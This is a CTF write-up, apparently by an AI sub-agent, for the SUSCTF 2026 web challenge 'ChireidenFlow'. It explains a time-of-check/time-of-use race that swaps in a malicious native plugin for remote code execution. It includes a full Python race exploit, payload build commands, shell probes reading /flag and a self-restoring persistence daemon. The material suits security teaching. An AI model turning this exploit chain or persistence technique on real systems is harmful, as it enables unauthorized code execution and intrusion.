# [SUSCTF@2026 266] ChireidenFlow — Writeup

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：266 ChireidenFlow / Web·Medium / 600（题面与本地台账快照记为 599 分，属动态分值）
- **赛事 / 平台**：SUSCTF@2026 正赛（ctf.seusus.com，game_id=9）；队伍 **Lucifer** / team 239
- **出题人**：Ko1sh1
- **授权目标 / 附件**：`exp/seusus-ctf/chal/9/266-ChireidenFlow/ChireidenFlow_source.zip`（3917 B，sha256 `f9d407e31b3a4d37ddf2ccd09402c5f5a3db5cf8c914d5e8af9eac706bcb060b`）→ 解出 4 个文件，全是要害：`app.rs`(3945 B) / `engine.rs`(4424 B) / `main.rs`(206 B) / `model.rs`(781 B)；题面 `.../题面.md`（437 B，sha256 `0ffe7373193329d6a39120829cfe43a58adde37e9a9796731e8293c8b4709f6d`）
- **题面原文**（逐字）：
  > 地灵殿信息部上线了内部的积木编排平台 **ChireidenFlow**。值班者可以把自研的**原生插件**（Rust 编译的 `.so`）发布到积木市场，再用「调用扩展」积木在编排流程里加载它们。
  >
  > 平台对每个上传的插件做**逐字节 SHA-256 白名单审核**，只有官方构建的插件才能过审😁。
- **服务面**：`axum` on `0.0.0.0:8080`（`main.rs:7`），`DefaultBodyLimit::max(64MB)`；路由 6 条（`app.rs:86-93`）：`GET /`、`/app.css`、`/app.js`、`GET /api/market`、`POST /api/market/publish?name=&version=`、`POST /api/flow/run` —— **无任何鉴权**，且**没有插件下载路由**。
- **常量**（`engine.rs:12-15`）：`PLUGINS_DIR=/opt/chireiden/plugins`、`WHITELIST=/opt/chireiden/whitelist`、`OFFICIAL_DIR=/opt/chireiden/official`、`RESEED_DELAY_MS=2000`。
- **接入方式**：平台给 traffic token，本地起隧道 `node wsrx-httpd.mjs sSXJftI4ZAiBmKaSI9WoB 8080 18090`，客户端打 `http://127.0.0.1:18090`。
- **Flag 格式要求**：小写前缀 `susctf{...}`（题面未要求大小写变体）。

## 关键事实（初始盘点）

- `GET /api/market` → `{"ok": true, "plugins": [{"approved": true, "name": "echo", "sha": "5d42defbbbba", "version": "official"}]}`（线上响应 97 B，见 `tunnel.log`）⇒ 真机**只有一个**官方件 `echo`；`sha` 只回前 12 位（`app.rs:38` 的 `&p.sha[..len.min(12)]`）。
- 6 条路由里没有下载/导出接口 ⇒ 官方 `echo.so` 的**字节拿不到**（后面所有死路都死在这一条上）。
- RCE 后读真机 `/opt/chireiden/whitelist`，逐字为 `5d42defbbbba7e8595acabb9435386ceeda01f5038376203016a14e622d7391d` ⇒ 与 market 的 `sha` 前缀一致 ⇒ **白名单条目 = 官方 `.so` 的逐字节 sha256**，不是别的什么东西。
- `POST /api/market/publish?name=echo` body=垃圾 → `approved:false`；等 2 s 后 `GET /api/market` 变成 `approved:true` ⇒ `schedule_reseed()` 真的把内存标志翻回了真（`engine.rs:118-127`）。
- `POST /api/flow/run {"steps":[{"kind":"plugin","name":"echo","input":"id; echo ---; cat /flag* 2>/dev/null; echo ---; ls -la /"}]}` → 200，2741 B，回显首行 `[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-0.so selflen=18984 ===` ⇒ **我们 18984 B 的 `.so` 被 `dlopen` 了，构造函数执行** = RCE。
- 同次回显 `uid=1000(app) gid=1000(app) groups=1000(app)` 与 `-r-------- 1 root root 30 Oct 16 10:54 flag` ⇒ 进程非 root，`cat /flag` 是空的。
- 同次回显 `-r-sr-xr-x 1 root root 14512 Oct 12 14:05 readflag` ⇒ 根目录躺着 **setuid 读旗助手**，即出题人给的取旗口（不要去挖内核）。
- 隧道侧逐请求记账（`tunnel.log`）：`[POST] /api/flow/run → 200 (1517ms, 2741B)` / `(1472ms, 1550B)` / `(1792ms, 1747B)` / `(1598ms, 1659B)`，与 `raw/*.json` 落盘大小逐字节相等（见验证节）。

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | SHA-256 白名单可在算法层绕过（碰撞 / 长度扩展 / 伪造官方字节） | RCE 后读 `/opt/chireiden/whitelist` 得 `5d42defbbbba…391d`，与 market 的 `sha=5d42defbbbba` 前缀逐字符一致 ⇒ 白名单就是官方 `.so` 的逐字节 sha256；且无下载路由，官方字节不可得 | ❌ 证伪（算法层是硬的，只能走逻辑错位） |
| 2 | 审核对象 ≠ 使用对象：检查读内存 `approved`，`dlopen` 读 150 ms 之后的磁盘字节 | 源码逐字对照（`engine.rs:78-87` 检查 / `:88` `sleep(150ms)` / `:90`+`:96` `copy` 磁盘 / `:98` `dlopen`）；真机在窗口内 publish `payload_raw.so`(18984 B)，回显 banner 出现 `selflen=18984` 且构造函数执行 | ✅ **证实**（banner + `uid=1000(app)` 回显） |
| 3 | `schedule_reseed()` 先写盘、后置 `approved=true`，白送一个「内存已可信 + 磁盘仍可控」的窗口 | `publish(垃圾)` → 等 2.4 s → `GET /api/market` 返回 `approved=true`（该 body 的 sha 必然不在白名单里，只可能是 reseed 翻的）；随后同名 flow 的窗口内换盘成功 | ✅ **证实**（`app.rs:61-65` + `engine.rs:119-127`） |
| 4 | 用文件名穿越（`../`、软链、`..%2f`）写到白名单 / 官方目录 | 源码 `valid_name()`（`app.rs:15-17`）只放 `[A-Za-z0-9_-]`，`/` 与 `.` 全拒 | ❌ 证伪 |
| 5 | 抢 `<PLUGINS_DIR>/.pub-<name>` 共享临时文件可绕过审核 | 该路径要求「某个 body 的 sha 在白名单里」，而官方 `.so` 字节拿不到（无下载路由） | ❌ 证伪 |
| 6 | 壳层输出可以任意字节直接写进 `<name>.out` | `engine.rs:102` 是 `read_to_string(&out).unwrap_or_else(\|_\| "loaded (no output)")`：出现**一个**非法 UTF-8 字节就整条静默丢弃；本地 mock 实测退化成 `loaded (no output)`，加 UTF-8 防火墙后恢复 | ❌ 证伪（原写法）→ ✅ 修正后证实 |

## 实际步骤与命令

### 1. 起隧道并摸市场

```bash
node "D:/AI/deepseek harness/dsh666/exp/mcp-browser/wsrx-httpd.mjs" \
     sSXJftI4ZAiBmKaSI9WoB 8080 18090
```

观察：`tunnel.log` 首行 `[httpd] 127.0.0.1:18090  →  wss://ctf.seusus.com/api/traffic/sSXJftI4ZAiBmKaSI9WoB?port=8080`，紧接着两次 `[GET] /api/market → 200 (1359ms, 97B)`。判断：隧道通、服务在 8080、单请求往返 1.3–1.8 s —— 这个延迟量级决定了后面 `lead` 必须按 ms 级扫描，不能照抄本地 mock 的数值。

### 2. 一条命令跑完整链（武装 reseed → 150 ms 窗口竞态）

```bash
python exploit.py http://127.0.0.1:18090
```

观察：`real_run2.log` 逐字 —— 首波即命中，回显里出现我们的 payload banner 与 `uid=1000(app)`：

```text
[*] payload payload_raw.so 18984B sha256=80d5de7b11b1edc3674530c7140302d9a17ccc1a65663b54137dbb4cd55e3753
[*] base=http://127.0.0.1:18090
[*] market: {"ok": true, "plugins": [{"approved": true, "name": "echo", "sha": "5d42defbbbba", "version": "official"}]}
[*] candidate names: ['echo']

[*] wave 0: arming reseed on ['echo']
    echo: approved=True
[*] wave 0: racing 1 names
    [echo] lead=20ms
[+] echo: payload executed
```

判断：首波（wave 0）`lead=20 ms` 就命中 —— `echo` 的内存 `approved=true` 是 reseed 给的，窗口内那次 `publish` 把我的 18984 B 覆盖到 `plugins/echo.so`，宿主 `copy` 到的就是我的字节；回显里 `id` 是 `uid=1000(app)`，`ls -la /` 里躺着 `-r-------- root root 30 flag` 与 `-r-sr-xr-x root root 14512 readflag`。

### 3. 用竞态换来的持久路径取旗

```bash
python exploit.py http://127.0.0.1:18090 --run echo \
  "/readflag; echo RC=True; /readflag 2>&1 | xxd | head -4"
```

观察：`real_readflag.log`（UTF-16 落盘）逐字 —— `/readflag` 直接吐出 flag：

```text
[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-1.so selflen=18984 ===
--- .in ---
/readflag; echo RC=True; /readflag 2>&1 | xxd | head -4
--- exec ---
susctf{CH1REldENa31f3fa3ba5d6}RC=True
sh: 1: xxd: not found
```

判断：payload 构造函数把 step 的 `input` 当 shell 脚本跑、stdout 写 `<name>.out`，宿主 `load_plugin` 末尾把它当这一步的输出返回 —— **一次 `flow/run` 一条命令**（`RC=True` 是驱动侧把 `$?` 提前展开的副作用，与本洞无关）。`xxd` 在镜像里不存在（那半句只留 `sh: 1: xxd: not found`），所以改用 `wc -c` / `sha256sum` / `stat` 做字节级核验。

### 4. 字节级核验

```bash
python exploit.py http://127.0.0.1:18090 --run echo \
  "echo -n 'BYTES='; /readflag | wc -c; echo -n 'SHA='; /readflag | sha256sum; echo -n 'FLAGFILE='; stat -c '%s %a %U' /flag"
```

观察：`real_bytes.log` 逐字 —— 长度与哈希两条独立佐证：

```text
BYTES=30
SHA=a158ef75be202ae07c596fbac10a49638b4b6711bbde1e9fb82236adc1b3e6cd  -
FLAGFILE=30 400 root
```

判断：`/readflag` 的字节数（30）= `/flag` 的 `stat` size（30）= flag 字符串长度（30），权限位 `400`、属主 `root`；这条 sha256 与我本地对 `susctf{CH1REldENa31f3fa3ba5d6}` 复算的 sha256 **逐字符相等** ⇒ 拿到的是整面旗。

### 5. 二次独立复现

```bash
python exploit.py http://127.0.0.1:18090 --run echo \
  "echo REPRO1; /readflag; echo; echo REPRO2; /readflag; echo; id; ls -la /readflag /flag"
```

观察：`real_repro.log` —— 两次 `/readflag` 输出同一串，且进程身份是 `uid=1000(app)`：`REPRO1` / `REPRO2` 两次 `/readflag` 输出同一串 `susctf{CH1REldENa31f3fa3ba5d6}`；`uid=1000(app) gid=1000(app) groups=1000(app)`；`-r-------- 1 root root 30 Oct 16 10:54 /flag`、`-r-sr-xr-x 1 root root 14512 Oct 12 14:05 /readflag`。判断：不是一次性侥幸，取旗路径与题目设计的 setuid 助手一致。

### 6. 本地 1:1 mock 对照（不依赖平台）

```bash
bash prep_mock.sh                        # WSL：重编 payload_raw.so + 起 mock_server.py 18080
python exploit.py http://127.0.0.1:18080  # Windows 侧同一份客户端
bash rawtest.sh                          # harness：复刻 load_plugin 的 copy+dlopen
```

观察：`raw/race_calc.json`（mock 端回显逐字）—— 同一份 payload 在自建 mock 上走出同构回显：`self=/tmp/cmock/plugins/.load-calc-1.so selflen=18984`、`uid=0(root) gid=0(root) groups=0(root)`、`ZTESTFLAG{iso279_a1b2c3}`；`expl_mock.log` 显示 mock 上 3 个官方名（`calc/greet/hello`）并行、`lead=20ms` 首波命中 `calc`。判断：同一份 payload 字节、同一条链在自建 mock 上走出结构完全相同的回显 ⇒ 链条成立且与平台无关（真机首波命中就是这一步的回报）。

### 7. payload 构建与自校验

```bash
gcc -O2 -shared -fPIC -nostdlib -ffreestanding -fno-stack-protector -fno-builtin \
    -o payload_raw.so payload_raw.c
readelf --dyn-syms payload_raw.so | awk '$7=="UND"{print $8}' | sort -u
readelf -V payload_raw.so 2>/dev/null | grep -o 'GLIBC_[0-9.]*' | sort -u
```

观察：产物 `.so` 18984 B，sha256 `80d5de7b11b1edc3674530c7140302d9a17ccc1a65663b54137dbb4cd55e3753` —— 与 `real_run1.log` 首行客户端自己打印的 `sha256=` **逐字符相等**（⇒ 真机上跑的确是这个文件）；`readelf --dyn-syms` 无任何 `UND` 符号、`GLIBC_*` 版本需求为空 ⇒ 构造函数进 `.init_array`，`RTLD_NOW` 不会因符号解析失败。

## 证据与产物路径

（每条都实测存在；大小与 sha256 为实算）

- `exp/seusus-ctf/266-ChireidenFlow/exploit.py` — 全链脚本（10750 B，sha256 `c1d0745b2883eacba70158e85d238b6c6594a6f2c3e2c8f6f952c57a28881c40`）
- `exp/seusus-ctf/266-ChireidenFlow/payload_raw.so` — 零导入符号 payload（18984 B，sha256 `80d5de7b11b1edc3674530c7140302d9a17ccc1a65663b54137dbb4cd55e3753`）
- `exp/seusus-ctf/266-ChireidenFlow/payload_raw.c` — payload 源码（19757 B，sha256 `b5e903882fee6bbde71ab8197482c1c4e7b02a6823fd436a26e48f8c092191e4`）
- `exp/seusus-ctf/266-ChireidenFlow/real_readflag.log` — 首次取旗回显（3074 B，sha256 `e0c3e38da0e18bda46d053bf81729d3cbf6f69361aa9b710514a158be387db17`）
- `exp/seusus-ctf/266-ChireidenFlow/real_bytes.log` — 字节级佐证（3292 B，sha256 `4cc4421da722a5e6b73433075b385ae84a5f1bc13145611736f4623f3d6f7749`）
- `exp/seusus-ctf/266-ChireidenFlow/real_repro.log` — 二次复现（3468 B，sha256 `9c02d6ccf11e1818145dad6cc75c38f6a6d72b993610dd5db3a5d08b93705046`）
- `exp/seusus-ctf/266-ChireidenFlow/real_run2.log` — 首波命中全过程（6354 B，sha256 `222d651836af709d841be5aa35412154533c58025b3c68399ad74f6bfba304e7`）
- `exp/seusus-ctf/266-ChireidenFlow/real_run1.log` — 隧道未起时的失败回显（984 B，sha256 `e8d08c7a2d4f11825e14dfee7b4a95fb600b7bbea28f4f5c7545a9b90b0a49a1`）
- `exp/seusus-ctf/266-ChireidenFlow/raw/run_1792148113.json` — 取旗那次的**原始 JSON 响应**（1550 B，sha256 `c7609f9bb277dc7dd8fa0ac44650f64c4e98c0f50751e21bce8ab5c5db71ffb7`）
- `exp/seusus-ctf/266-ChireidenFlow/raw/race_echo.json` — 竞态命中那次的原始响应（2741 B，sha256 `e586a20115b49547f30ce1e50182af4d438e9af8f6d2ac6754b92bb7705c6a89`）
- `exp/seusus-ctf/266-ChireidenFlow/raw/race_calc.json` — 本地 mock 端到端回显（108597 B，sha256 `72c348dcd3432beeb9cf9696f858338b7cd73191c9412bece1b9ad011c306128`）
- `exp/seusus-ctf/266-ChireidenFlow/tunnel.log` — 隧道逐请求日志（1641 B，sha256 `e36f60a4fb280c356c81629f23d9cd5dc2afacd3f8220427d8915909a060107e`）
- `exp/seusus-ctf/266-ChireidenFlow/flow_output.txt` — payload 原生兜底扫描回显（2718 B，sha256 `81922dc75fc59e412be9d500c605c9fdd398c8a5fda6b824fccc4b45f34d0d02`）
- `exp/seusus-ctf/266-ChireidenFlow/mock_server.py` — 1:1 语义复刻（8225 B，sha256 `1d6c932efd61c6cef175de5dc8a1f8215a7888f0075acfcfe384c7df6a29c96e`）
- `exp/seusus-ctf/266-ChireidenFlow/harness.c` — 本地 copy+dlopen 夹具（1404 B，sha256 `c0cfbdb820fd7d919c861b7a8f952bcf607e5b4cd017125bc5bc0031bb526c05`）
- `exp/seusus-ctf/266-ChireidenFlow/post.py` — 取证扫荡脚本（2084 B，sha256 `524690971fbd2160e5ce9e0b8c63a9af47986b9ac573e76fbbd91dc7dc587d60`）
- 附件与题面：`exp/seusus-ctf/chal/9/266-ChireidenFlow/ChireidenFlow_source.zip`（3917 B，sha256 `f9d407e31b3a4d37ddf2ccd09402c5f5a3db5cf8c914d5e8af9eac706bcb060b`）、`.../题面.md`（437 B，sha256 `0ffe7373193329d6a39120829cfe43a58adde37e9a9796731e8293c8b4709f6d`）
- 台账：`exp/seusus-ctf/266-ChireidenFlow/flag-ledger.md`（2129 B，sha256 `0067a7f71243ba3f5ca1c41cca514c470025d39a35fb05f8c25cb724c4933a18`）、`LEDGER.md`（6229 B，sha256 `85454b473e519616f4d000431eb63841fa7755d94bcfc8dc80fccbd1853b36e0`）
- 源码副本（供复核）：`exp/seusus-ctf/266-ChireidenFlow/app.rs`（3945 B，sha256 `18f8ec24f01d20bd91387e86453c4636f0fb7104036466bbc2c3d6db5548eff2`）、`engine.rs`（4424 B，sha256 `43ba17e3e5f23d66d8db357785bf98451a3ccb6a9154e48e1f8c0fef86e44b47`）

## 有效路线

一句话链路：`GET /api/market 拿官方名 echo → publish 垃圾体武装 reseed（2 s 后内存 approved=true）→ 并发 flow/run（过检查后 sleep 150ms）与 publish 恶意 .so(18984 B) → 宿主 copy 到的是我的字节 → dlopen 构造函数 = RCE → 把 step 的 input 当 shell 跑、stdout 写 echo.out 回显 → /readflag 出旗；payload 再 fork 守护进程把盘上 echo.so 换回来 ⇒ 免竞态持久 shell`

## 失败与调整

- **payload 自定位取到已删除的旧副本**：源码推演以为 `dlopen` 直接吃 `plugins/<name>.so`，实际 `engine.rs:95-98` 是先 `copy` 到 `.load-<name>-<n>.so` 再 `dlopen`；宿主从不 `dlclose`，`/proc/self/maps` 里 `.load-*` 条目累积，排最前（最低地址）的往往是早被删掉的旧副本 —— 读到 0 长度，守护进程起不来（真机现象：第一次执行成功、之后没有持久性）⇒ 调整：取「**最后一个仍然存在的**」条目，兜底退到取 `plugins/` 下**最新写入的 `<name>.in`**（`load_plugin` 在 copy 之前刚写，用 `newfstatat` 比 mtime，依旧不需要 libc）。
- **`.out` 里有一个非法 UTF-8 字节，整条回显被静默吞掉**：第一版 payload 把 `/` 下名字含 `flag` 的 ELF/二进制也 dump 进 `<name>.out`，撞上 `engine.rs:102` 的 `read_to_string(...).unwrap_or_else(...)` —— 现象：明明 payload 跑了，回显却是 `loaded (no output)`（本地 mock 里同款现象是 `UnicodeDecodeError`）⇒ 调整：payload 所有输出过一层 **UTF-8 防火墙**（按 Rust `str::from_utf8` 同款规则：拒 overlong、拒代理对 `ED A0..`、拒 `> U+10FFFF`，非法字节替换为 `?`），且 shell 输出走 `pipe` 读回来再落盘，**不能**直接 `dup2` 到 `.out`。
- **同名并发 flow 互删 `<name>.out`**：`load_plugin` 在 sleep 之后第一件事就是 `remove_file(out)`（`engine.rs:92`），两条同名 flow 并发时先落地的那条被后到的删掉文件（或读到 0 字节）—— 现象「payload 跑了、回显却是 `loaded (no output)`」⇒ 调整：**并行度只来自不同插件名**，同一个名字一次只发一条 flow。真机只有 `echo` 一个官方名 ⇒ 并行度=1，改为靠 `lead` 多档扫描（20/40/60/80/100/130 ms）+ 多波重试保命中率。
- **第一版 payload 依赖 libc**：`stat/lstat` 带出 `GLIBC_2.33` 版本需求，镜像若更旧 `RTLD_NOW` 直接失败 ⇒ 调整：`gcc -O2 -shared -fPIC -nostdlib -ffreestanding -fno-stack-protector -fno-builtin` + 内联汇编裸 `syscall`，`readelf --dyn-syms` 零 `UND`、`GLIBC_*` 需求为空 ⇒ glibc / musl 通吃。
- **`xxd` 在镜像里不存在**：`/readflag 2>&1 | xxd | head -4` 那一半只留下 `sh: 1: xxd: not found` ⇒ 调整：改用 `wc -c` + `sha256sum` + `stat -c '%s %a %U'` 做字节级核验（`real_bytes.log`），并在本地复算 flag 字符串的 sha256 与真机对齐。
- **隧道掉线 / 客户端崩在打印**：`real_run1.log` 里首跑是 `no official name in market - > probing wordlist…` 后 `[!] no official plugin name`，根因是 `<urlopen error [WinError 10061] 目标计算机积极拒绝…>`（隧道当时没起），`raw/market_discover.json` 同因；`run_test.log` 另有一次从 PowerShell 调 python 时 GBK 控制台打印 🚩 抛 `UnicodeEncodeError: 'gbk' codec can't encode character '\U0001f6a9' in position 9917` ⇒ 调整：隧道改用 `tunnel266.cmd` 自重启守护（`timeout /t 1` + `goto loop`），客户端 `main()` 开头 `sys.stdout.reconfigure(encoding="utf-8", errors="replace")`，重跑即通。

## 结果及验证方法

- **结果**：`susctf{CH1REldENa31f3fa3ba5d6}`
- **验证 ① 真机原始回显（平台侧）**：`raw/run_1792148113.json` 是 `/api/flow/run` 的**未加工响应**，其 `"output"` 字段逐字含 `--- exec ---\nsusctf{CH1REldENa31f3fa3ba5d6}RC=True`；`flow_output.txt`（2718 B）与 `real_readflag.log` 是同一串的文本落盘。
- **验证 ② 二次独立复现**：`real_repro.log` 里 `REPRO1` / `REPRO2` 两次 `/readflag` 输出同一串；`real_run2.log` 显示是 wave 0 首波命中（`lead=20ms`），不是反复试出来的偶然。
- **验证 ③ 字节级核验（长度 + 哈希）**：真机 `/readflag | wc -c` = `BYTES=30`，`stat -c '%s %a %U' /flag` = `FLAGFILE=30 400 root`，本地 `len("susctf{CH1REldENa31f3fa3ba5d6}")` = **30** —— 三者相等 ⇒ 拿到的是整面旗而非截断前缀；真机 `/readflag | sha256sum` = `a158ef75be202ae07c596fbac10a49638b4b6711bbde1e9fb82236adc1b3e6cd`，本地 `sha256(b"susctf{CH1REldENa31f3fa3ba5d6}")` **逐字符相等**。明文 hex（本地复算；镜像无 `xxd`）：`7375736374667b43483152456c64454e613331663366613362613564367d` → 头 7 字节 `73 75 73 63 74 66 7b` = `susctf{`，尾字节 `7d` = `}`，全长 30 字节。
- **验证 ④ 响应字节数与隧道记账对照（Content-Length 等价）**：`tunnel.log` 记 `[POST] /api/flow/run → 200 (1517ms, **2741B**)` ⇔ `raw/race_echo.json` 落盘 **2741 B**；`(1472ms, **1550B**)` ⇔ `raw/run_1792148113.json` **1550 B**；`(1792ms, **1747B**)` ⇔ `raw/run_1792148126.json` **1747 B**；`(1598ms, **1659B**)` ⇔ `raw/run_1792148133.json` **1659 B** —— 四对全部逐字节相等 ⇒ 落盘证据没有被编码/编辑器污染。
- **验证 ⑤ 平台无关的本地 mock 对照**：`raw/race_calc.json`（自建 `mock_server.py`，1:1 复刻 150 ms 窗口 + 2 s reseed + `dlopen`）回显 `self=/tmp/cmock/plugins/.load-calc-1.so selflen=18984`、`uid=0(root)`、`ZTESTFLAG{iso279_a1b2c3}` —— 与真机同一份 payload、同一条链，只有 flag 内容与路径前缀不同。
- **验证 ⑥ 白名单真值对照**：真机读出的 `/opt/chireiden/whitelist` = `5d42defbbbba…391d`，与 `GET /api/market` 的 `sha: "5d42defbbbba"` 前缀一致 ⇒ 白名单 = 官方 `echo.so` 的逐字节 sha256，正好解释了它为什么不可伪造。
- 提交状态：平台提交由主控（单一写者）完成，本子代理**未提交**；flag 按题面小写前缀格式书写。

## exp

```python
#!/usr/bin/env python3
"""ChireidenFlow (SUSCTF 2026, #266) exploit.
保存路径: exp/seusus-ctf/266-ChireidenFlow/exploit.py

Bug: check-vs-use mismatch in engine.rs::load_plugin()
    approved = state.plugins[name].approved;   // in-memory flag
    if !approved { return "rejected" }
    tokio::time::sleep(150ms).await;           // <-- WINDOW
    copy(plugins/<name>.so -> plugins/.load-<name>-<n>.so)
    dlopen(tmp, RTLD_NOW)                      // <-- bytes that actually run
and engine.rs::schedule_reseed() flips the map to approved=true only *after*
overwriting plugins/<name>.so with the official build.

Chain:
 1. publish a non-whitelisted body under the name of an official plugin
    (GET /api/market, version=="official") -> approved=false + reseed armed (+2s)
 2. after the reseed: map[name].approved == true, disk == official bytes
 3. fire /api/flow/run, then inside its 150ms sleep publish our malicious .so
    over plugins/<name>.so -> load_plugin copies OUR file and dlopen()s it
 4. payload ctor runs the step "input" as a shell script and writes
    <name>.out (returned as the step output == RCE) and leaves a daemon that
    keeps restoring itself, so later runs need no race

One flow per official name per wave: the <name>.out file is shared by
concurrent loads of the same name, so parallelism comes from distinct names.

usage:
  exploit.py <base_url>                  full chain + PROBE
  exploit.py <base_url> --market         list market
  exploit.py <base_url> --run NAME CMD   run a command on the persistent path
"""
import sys, os, time, json, hashlib, threading
import urllib.request, urllib.parse, urllib.error

HERE = os.path.dirname(os.path.abspath(__file__))
LOG = os.path.join(HERE, "raw")


def pick_payload():
    for c in ("payload_raw.so", "payload.so"):
        p = os.path.join(HERE, c)
        if os.path.exists(p):
            return p
    raise SystemExit("no payload .so built")


PAYLOAD = pick_payload()

PROBE = "id; echo ---; cat /flag* 2>/dev/null; echo ---; ls -la /"


def http(method, url, body=None, timeout=180):
    req = urllib.request.Request(url, data=body, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/octet-stream")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()


def market(base):
    st, b = http("GET", base + "/api/market")
    try:
        return json.loads(b)
    except Exception:
        return {"ok": False, "raw": b.decode("utf8", "replace")}


def publish(base, name, data, version="1.0"):
    q = urllib.parse.urlencode({"name": name, "version": version})
    return http("POST", base + "/api/market/publish?" + q, data)


def run_flow(base, name, cmd, timeout=180):
    body = json.dumps({"steps": [{"kind": "plugin", "name": name, "input": cmd}]}).encode()
    req = urllib.request.Request(base + "/api/flow/run", data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()


def flow_text(raw):
    try:
        return json.loads(raw.decode("utf8", "replace")).get("output", "")
    except Exception:
        return raw.decode("utf8", "replace")


def executed(txt):
    """our payload's banner (raw-syscall build prints 'chireiden raw pwn')"""
    return "chireiden raw pwn" in txt or "chireiden pwn" in txt


def save(tag, data):
    os.makedirs(LOG, exist_ok=True)
    with open(os.path.join(LOG, tag), "wb") as f:
        f.write(data if isinstance(data, bytes) else str(data).encode())


def approved_of(base, name):
    for p in market(base).get("plugins", []):
        if p["name"] == name:
            return p.get("approved"), p
    return None, None


def race_one(base, name, payload, results, lead=0.030, second=0.060):
    """one flow (passes the approved check) + our .so published inside its 150ms sleep.
    Two publishes at different offsets cover tunnel-latency jitter; the map flag the
    flow already consumed is irrelevant afterwards."""
    box = {}

    def flow():
        box["flow"] = run_flow(base, name, PROBE)

    t = threading.Thread(target=flow)
    t.start()
    time.sleep(lead)
    box["pub"] = publish(base, name, payload)
    time.sleep(max(0.0, second - lead))
    box["pub2"] = publish(base, name, payload)
    t.join()
    st, raw = box["flow"]
    txt = flow_text(raw)
    save(f"race_{name}.json", raw)
    results[name] = txt
    if executed(txt):
        return True
    print(f"    [{name}] flow={st} pub={box['pub'][0]}/{box['pub2'][0]} :: {txt.strip()[:140]}")
    return False


def exploit(base, names, payload, waves=8, leads=(0.020, 0.040, 0.060, 0.080, 0.100, 0.130)):
    """lead = delay between firing the flow (its approved check) and the publish
    that swaps the on-disk .so inside the 150ms window.  Real latency differs from
    the mock, so sweep several offsets across waves instead of trusting one."""
    junk = b"CHIREIDEN-ARM-" + os.urandom(8)
    for attempt in range(waves):
        print(f"\n[*] wave {attempt}: arming reseed on {names}")
        ths = [threading.Thread(target=publish, args=(base, n, junk + n.encode())) for n in names]
        for t in ths: t.start()
        for t in ths: t.join()
        time.sleep(2.5)
        live = []
        for n in names:
            ap, p = approved_of(base, n)
            print(f"    {n}: approved={ap}")
            if ap:
                live.append(n)
        if not live:
            print("[!] no name got approved (no official/<name>.so on the server?)")
            return None, None

        print(f"[*] wave {attempt}: racing {len(live)} names")
        results = {}
        ths = []
        for i, n in enumerate(live):
            lead = leads[(attempt + i) % len(leads)]
            print(f"    [{n}] lead={lead*1000:.0f}ms")
            t = threading.Thread(target=race_one, args=(base, n, payload, results, lead, lead + 0.045))
            t.start(); ths.append(t); time.sleep(0.02)
        for t in ths: t.join()
        for n, txt in results.items():
            if executed(txt):
                print(f"[+] {n}: payload executed")
                return n, txt

        # a losing flow may have wiped the winner's .out; the daemon (if any run
        # happened) also keeps our .so on disk -> plain probe after the reseed
        print("[*] no output; waiting for reseed then probing the persistent path")
        time.sleep(2.5)
        for n in live:
            st, raw = run_flow(base, n, PROBE)
            txt = flow_text(raw)
            save(f"persist_{n}.json", raw)
            if executed(txt):
                print(f"[+] {n}: persistent path live")
                return n, txt
            print(f"    [{n}] persist :: {txt.strip()[:140]}")
    return None, None


WORDS = ("hello greet calc add sum echo demo test sample example plugin plugin1 official "
         "chireiden koishi satori orin utsuho rin okuu yugi parsee yamame ryuunosu "
         "flow flow1 ext extension native native1 lib lib1 rust so tool util tools "
         "koishi_plugin satori_plugin chireiden_plugin hello_world world upper lower "
         "reverse calc2 math json upper_str").split()


def discover_approved(base, cands):
    """arm a reseed on every candidate in parallel; a name only becomes approved if
    /opt/chireiden/official/<name>.so exists -> free oracle for official names"""
    junk = b"CHIREIDEN-DISCOVER-" + os.urandom(8)
    ths = [threading.Thread(target=publish, args=(base, n, junk + n.encode())) for n in cands]
    for t in ths: t.start()
    for t in ths: t.join()
    time.sleep(2.6)
    hit = []
    for p in market(base).get("plugins", []):
        if p.get("approved") and p["name"] in cands:
            hit.append(p["name"])
    return hit


def main():
    try:                 # Windows console defaults to cp936 -> never die while printing
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    base = sys.argv[1].rstrip("/")
    args = sys.argv[2:]

    if "--market" in args:
        print(json.dumps(market(base), indent=1))
        return 0

    if "--run" in args:
        name = args[args.index("--run") + 1]
        cmd = args[args.index("--run") + 2] if len(args) > args.index("--run") + 2 else PROBE
        st, raw = run_flow(base, name, cmd)
        print(f"[{st}]")
        txt = flow_text(raw)
        save(f"run_{int(time.time())}.json", raw)
        open(os.path.join(LOG, f"run_{int(time.time())}.txt"), "w", encoding="utf8").write(txt)
        print(txt)
        return 0

    if "--payload" in args:                 # force a specific .so (raw vs glibc build)
        global PAYLOAD
        PAYLOAD = os.path.join(HERE, args[args.index("--payload") + 1])

    with open(PAYLOAD, "rb") as f:
        payload = f.read()
    print(f"[*] payload {os.path.basename(PAYLOAD)} {len(payload)}B sha256={hashlib.sha256(payload).hexdigest()}")
    print(f"[*] base={base}")

    m = market(base)
    save("market_initial.json", json.dumps(m, indent=1))
    print(f"[*] market: {json.dumps(m)[:800]}")
    names = [p["name"] for p in m.get("plugins", []) if p.get("version") == "official"]
    if not names:
        names = [p["name"] for p in m.get("plugins", []) if p.get("approved")]
    print(f"[*] candidate names: {names}")
    if not names:
        print("[*] no official name in market -> probing wordlist for official counterparts")
        bb = discover_approved(base, WORDS)
        save("market_discover.json", json.dumps(market(base), indent=1))
        print(f"[*] wordlist hits: {bb}")
        names = bb
    if not names:
        print("[!] no official plugin name -> cannot arm a reseed")
        return 2

    wave_n = 8
    if "--waves" in args:
